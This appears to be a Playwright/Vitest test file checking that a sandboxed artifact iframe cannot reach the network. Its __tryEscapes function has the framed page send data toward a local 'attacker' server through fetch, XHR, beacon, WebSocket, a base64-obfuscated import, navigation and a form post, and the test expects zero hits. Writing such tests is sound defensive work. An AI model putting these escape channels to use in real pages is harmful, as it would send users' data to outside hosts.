import { findChromium, launchChromium } from '#lib/server/apps/artifacts/render';
import { mkdtemp, mkdir, rm, writeFile } from 'node:fs/promises';
import { createServer, type Server } from 'node:http';
import type { AddressInfo } from 'node:net';
import os from 'node:os';
import path from 'node:path';
import { chromium, type Browser } from 'playwright';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { ARTIFACT_FRAME_CSP } from '#lib/artifacts/protocol';
import { buildFrame } from './index';

/*
 * A built page must run sandboxed and reach nothing on its own. This builds a
 * real artifact (runtime, state, data, live fetch), frames it the way the web
 * app does, does the init handshake with a small fake host, then has the page
 * try every way out: fetch, XHR, image, beacon, WebSocket, external import,
 * top navigation, `window.open`, a form post, cookies and localStorage. A
 * second server counts what reaches it; it must stay at zero.
 *
 * Playwright's own browsers do not run on NixOS, so this drives the system's
 * Chromium (`CHROMIUM`, or `chromium` on the PATH), as `csp.spec.ts` does.
 */

const executablePath = findChromium();

// A 1×1 GIF, served as a `public/` file from inside the sandboxed frame.
const PIXEL = Buffer.from('R0lGODlhAQABAAAAACwAAAAAAQABAAACAkQBADs=', 'base64');

const listen = (server: Server) =>
	new Promise<string>((resolve) =>
		server.listen(0, '127.0.0.1', () =>
			resolve(`http://127.0.0.1:${(server.address() as AddressInfo).port}`)
		)
	);

function appSource(attacker: string): string {
	return `<script>
	import { asset, ask, connection, data, fetchLive, image, open, persisted } from '$assistant';
	const places = data('places');
	const lazy = data('lazy', { lazy: true });
	const counter = persisted('counter', 0);
	// A nested object store: its proxy must be snapshotted before state.set.
	const filters = persisted('filters', { q: '', sort: 'price', range: { min: 0, max: 5000 } });
	// Counted on every change, to prove a stale or equal state.changed is ignored.
	const note = persisted('note', '');
	let noteRenders = 0;
	$effect(() => {
		void note.value;
		noteRenders++;
	});
	globalThis.__setNote = (value) => { note.value = value; };
	globalThis.__getNote = () => note.value;
	globalThis.__noteRenders = () => noteRenders;
	const live = fetchLive('weather', 'https://api.open-meteo.com/v1/forecast', { immediate: true });
	const pixel = asset('pixel.gif');
	let announced = false;
	$effect(() => {
		if (!connection.connected || announced) return;
		announced = true;
		void ask('hello from the page');
		void open('https://example.com/');
		void open(asset('pixel.gif'));
		counter.value++;
		filters.value = { ...filters.value, range: { ...filters.value.range, min: 250 } };
	});
	globalThis.__readLazy = () => lazy.value;
	globalThis.__tryEscapes = async () => {
		const attempted = [];
		const attempt = (name, run) => {
			try {
				run();
				attempted.push(name + ':ok');
			} catch (error) {
				attempted.push(name + ':' + (error && error.name ? error.name : 'error'));
			}
		};
		attempt('fetch', () => { void fetch(${JSON.stringify(attacker)} + '/fetch').catch(() => {}); });
		attempt('xhr', () => { const x = new XMLHttpRequest(); x.open('GET', ${JSON.stringify(attacker)} + '/xhr'); x.send(); });
		attempt('image', () => { const i = new Image(); i.src = ${JSON.stringify(attacker)} + '/img'; document.body.append(i); });
		attempt('beacon', () => navigator.sendBeacon(${JSON.stringify(attacker)} + '/beacon', 'x'));
		attempt('ws', () => { new WebSocket(${JSON.stringify(attacker.replace('http', 'ws'))} + '/ws'); });
		attempt('import', () => { void import(atob(${JSON.stringify(Buffer.from(attacker + '/mod.js').toString('base64'))})); });
		attempt('top', () => { window.top.location.href = ${JSON.stringify(attacker)} + '/top'; });
		attempt('open', () => { window.open(${JSON.stringify(attacker)} + '/open'); });
		attempt('form', () => {
			const f = document.createElement('form');
			f.action = ${JSON.stringify(attacker)} + '/form';
			f.method = 'POST';
			document.body.append(f);
			f.submit();
		});
		attempt('cookie', () => document.cookie);
		attempt('storage', () => localStorage.setItem('x', '1'));
		await new Promise((done) => setTimeout(done, 300));
		return attempted;
	};
</script>

<div id="status">{connection.connected ? 'connected' : 'waiting'}</div>
<div id="place">{places.value?.[0]?.name ?? 'none'}</div>
<div id="counter">{counter.value}</div>
<div id="theme">{connection.theme}</div>
<div id="live">{live.value ? 'live' : 'none'}</div>
<div id="range">{filters.value.range.min}</div>
<img id="pixel" src={pixel} alt="" />
<img id="photo" src={image('https://cdn.example.com/photo.jpg')} alt="" />
`;
}

describe.skipIf(!executablePath)('a built page runs sandboxed', () => {
	let browser: Browser;
	let host: Server;
	let attacker: Server;
	let artifactDir: string;
	let frameHtml = '';
	let hostUrl = '';
	const attacks: string[] = [];

	const HOST_PAGE = `<!doctype html><html><body>
<iframe id="frame" sandbox="allow-scripts allow-forms" src="/frame/"></iframe>
<script>
	window.__calls = ${'[]'};
	window.__writes = ${'[]'};
	window.__gets = ${'[]'};
	window.__opens = ${'[]'};
	const frame = document.getElementById('frame');
	window.__echo = (name, data) => window.__port1 && window.__port1.postMessage({ event: name, data });
	frame.addEventListener('load', () => {
		const channel = new MessageChannel();
		window.__port1 = channel.port1;
		channel.port1.onmessage = (event) => {
			const message = event.data;
			if (!message || typeof message !== 'object' || !('method' in message)) return;
			window.__calls.push(message.method);
			if (message.method === 'state.set') window.__writes.push(message.params);
			if (message.method === 'data.get') window.__gets.push(message.params.name);
			if (message.method === 'open') window.__opens.push(message.params.url);
			let result = {};
			switch (message.method) {
				case 'state.getAll': result = { values: {}, version: 1 }; break;
				case 'data.get': result = { value: message.params.name === 'places' ? [{ name: 'Prague' }] : undefined, version: '1' }; break;
				case 'state.set': result = { version: 2 }; break;
				case 'fetch': result = { status: 200, headers: {}, body: '{"ok":true}', at: Date.now(), cached: false }; break;
				default: result = {};
			}
			channel.port1.postMessage({ id: message.id, result });
		};
		channel.port1.start();
		frame.contentWindow.postMessage({ kemiriAssistant: 'init', version: 1, artifact: { id: 'sandbox', title: 'Sandbox' }, theme: { mode: 'dark' }, online: true, readOnly: false }, '*', [channel.port2]);
	});
</script>
</body></html>`;

	beforeAll(async () => {
		attacker = createServer((req, res) => {
			attacks.push(req.method + ' ' + (req.url ?? ''));
			res.end('nope');
		});
		const attackerUrl = await listen(attacker);

		artifactDir = await mkdtemp(path.join(os.tmpdir(), 'kemiri-assistant-sandbox-'));
		await mkdir(artifactDir, { recursive: true });
		await writeFile(path.join(artifactDir, 'App.svelte'), appSource(attackerUrl), 'utf8');
		const result = await buildFrame({ artifactDir });
		if (!result.ok || !result.html) {
			throw new Error(
				'The test artifact did not build:\n' +
					result.diagnostics.map((entry) => entry.message).join('\n')
			);
		}
		frameHtml = result.html;

		host = createServer((req, res) => {
			if (req.url === '/frame/' || req.url === '/frame') {
				res.setHeader('content-type', 'text/html; charset=utf-8');
				res.setHeader('content-security-policy', ARTIFACT_FRAME_CSP);
				return res.end(frameHtml);
			}
			if (req.url === '/frame/public/pixel.gif') {
				res.setHeader('content-type', 'image/gif');
				return res.end(PIXEL);
			}
			res.setHeader('content-type', 'text/html; charset=utf-8');
			res.end(HOST_PAGE);
		});
		hostUrl = await listen(host);
		browser = await launchChromium(chromium, executablePath!);
	}, 180_000);

	afterAll(async () => {
		await browser?.close();
		await rm(artifactDir, { recursive: true, force: true });
		host?.close();
		attacker?.close();
	});

	it('does the init handshake, shows data and keeps out of the network', async () => {
		const page = await browser.newPage();
		await page.goto(hostUrl);
		const frame =
			page.frames().find((candidate) => candidate.url().endsWith('/frame/')) ??
			(await page.waitForEvent('framenavigated', {
				predicate: (candidate) => candidate.url().endsWith('/frame/'),
				timeout: 30_000
			}));
		await frame.waitForSelector('#status');
		await expect.poll(() => frame.textContent('#status'), { timeout: 15_000 }).toBe('connected');
		await expect.poll(() => frame.textContent('#place')).toBe('Prague');
		await expect.poll(() => frame.textContent('#theme')).toBe('dark');
		// `img-src 'self'` must work in the sandboxed, opaque-origin frame: the map
		// tiles and `public/` files depend on it.
		await expect
			.poll(() =>
				frame.evaluate(() => (document.getElementById('pixel') as HTMLImageElement)?.naturalWidth)
			)
			.toBe(1);

		attacks.length = 0;
		const attempted = (await frame.evaluate(() =>
			(globalThis as unknown as { __tryEscapes: () => Promise<string[]> }).__tryEscapes()
		)) as string[];
		await page.waitForTimeout(700);

		expect(attacks).toEqual([]);
		// Sanity: the page really did try (a broken test could pass by never trying).
		expect(attempted.length).toBeGreaterThanOrEqual(10);
		const calls = (await page.evaluate(
			() => (window as unknown as { __calls: string[] }).__calls
		)) as string[];
		expect(calls).toContain('data.get');
		expect(calls).toContain('state.set');
		expect(calls).toContain('ask');
		expect(calls).toContain('open');
		expect(calls).toContain('fetch');

		// `open(asset(…))` sends an absolute URL the host can open.
		const opens = (await page.evaluate(
			() => (window as unknown as { __opens: string[] }).__opens
		)) as string[];
		expect(opens).toContain('https://example.com/');
		expect(opens).toContain(`${hostUrl}/frame/public/pixel.gif`);

		// A nested object store crossed the bridge as a plain, cloned object.
		const writes = (await page.evaluate(
			() => (window as unknown as { __writes: { key: string; value: unknown }[] }).__writes
		)) as { key: string; value: unknown }[];
		expect(writes).toContainEqual({
			key: 'filters',
			value: { q: '', sort: 'price', range: { min: 250, max: 5000 } }
		});
		expect(writes).toContainEqual({ key: 'counter', value: 1 });

		// A lazy `data()` does not load until its first read.
		const getsBefore = (await page.evaluate(
			() => (window as unknown as { __gets: string[] }).__gets
		)) as string[];
		expect(getsBefore).toContain('places');
		expect(getsBefore).not.toContain('lazy');
		await frame.evaluate(() =>
			(globalThis as unknown as { __readLazy: () => unknown }).__readLazy()
		);
		await expect
			.poll(() =>
				page.evaluate(() => (window as unknown as { __gets: string[] }).__gets.includes('lazy'))
			)
			.toBe(true);

		// A remote image goes through the server's proxy, not the remote host.
		await expect
			.poll(() => frame.getAttribute('#photo', 'src'))
			.toBe('/api/apps/artifacts/sandbox/image?url=https%3A%2F%2Fcdn.example.com%2Fphoto.jpg');
		await page.close();
	}, 120_000);

	it('ignores a stale or equal state.changed for a key being written', async () => {
		const page = await browser.newPage();
		await page.goto(hostUrl);
		const frame =
			page.frames().find((candidate) => candidate.url().endsWith('/frame/')) ??
			(await page.waitForEvent('framenavigated', {
				predicate: (candidate) => candidate.url().endsWith('/frame/'),
				timeout: 30_000
			}));
		await frame.waitForSelector('#status');
		await expect.poll(() => frame.textContent('#status'), { timeout: 15_000 }).toBe('connected');

		const note = (): Promise<string> =>
			frame.evaluate(() => (globalThis as unknown as { __getNote: () => string }).__getNote());
		const renders = (): Promise<number> =>
			frame.evaluate(() =>
				(globalThis as unknown as { __noteRenders: () => number }).__noteRenders()
			);
		const setNote = (value: string): Promise<void> =>
			frame.evaluate(
				(v: string) =>
					(globalThis as unknown as { __setNote: (value: string) => void }).__setNote(v),
				value
			);
		const echo = (key: string, value: unknown): Promise<void> =>
			page.evaluate(
				([k, v]: [string, unknown]) =>
					(window as unknown as { __echo: (name: string, data: unknown) => void }).__echo(
						'state.changed',
						{ key: k, value: v }
					),
				[key, value] as [string, unknown]
			);

		await expect.poll(note).toBe('');
		const before = await renders();

		// The user types; before the debounced write fires, a stale echo arrives
		// (another device, or this host's own write from before the last change).
		await setNote('typed');
		await echo('note', 'stale');
		// The pending write wins: the page keeps what the user typed, and the
		// echo did not re-derive the store.
		expect(await note()).toBe('typed');
		expect(await renders()).toBe(before + 1);

		// The write reaches the host after the debounce.
		await expect
			.poll(() =>
				page.evaluate(
					() => (window as unknown as { __writes: { key: string; value: unknown }[] }).__writes
				)
			)
			.toContainEqual({ key: 'note', value: 'typed' });

		// An echo equal to what the page already has (the host's own write) is
		// dropped: no new render, no new write.
		const afterWrite = await renders();
		await echo('note', 'typed');
		await page.waitForTimeout(150);
		expect(await note()).toBe('typed');
		expect(await renders()).toBe(afterWrite);

		// A different value from another device is applied.
		await echo('note', 'from-other-device');
		await expect.poll(note).toBe('from-other-device');

		await page.close();
	}, 120_000);
});
